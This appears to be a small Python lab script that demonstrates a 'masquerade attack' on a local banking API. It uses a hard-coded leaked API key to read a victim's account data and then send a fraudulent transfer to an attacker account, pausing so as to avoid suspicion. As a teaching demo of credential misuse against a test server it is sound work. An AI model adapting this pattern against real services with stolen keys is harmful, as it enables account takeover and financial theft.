import requests
import time

BASE_URL = "http://127.0.0.1:5000"

# Attacker obtained leaked API key
LEAKED_API_KEY = "APIKEY12345"

headers = {
    "X-API-Key": LEAKED_API_KEY,
    "Content-Type": "application/json"
}
# Scenario: The Attacker gains access through the leaked API Key.
# Accesses the user's sensitive data and transfers the funds to their own private account whis masquerading as the user.
print("[Attacker: Unauthorized User] (Masquerade Attack)")

# Step 1: Retrieve victim account data
print("\n[*] Accessing victim account...")
response = requests.get(f"{BASE_URL}/account", headers=headers)

if response.status_code == 200:
    victim_data = response.json()
    print("[+] Victim Account Info:", victim_data)
else:
    print("[-] Could not access account.")
    exit()

time.sleep(2)  # Slow down attack to avoid suspicion

# Step 2: Transfer funds to attacker account
print("\n[*] Initiating fraudulent transfer...")
transfer_payload = {
    "to_account": "BADGUY001",
    "amount": 1000
}

response = requests.post(
    f"{BASE_URL}/transfer",
    headers=headers,
    json=transfer_payload
)

if response.status_code == 200:
    print("[+] Fraudulent Transfer Successful:")
    print(response.json())
else:
    print("[-] Transfer Failed:", response.status_code)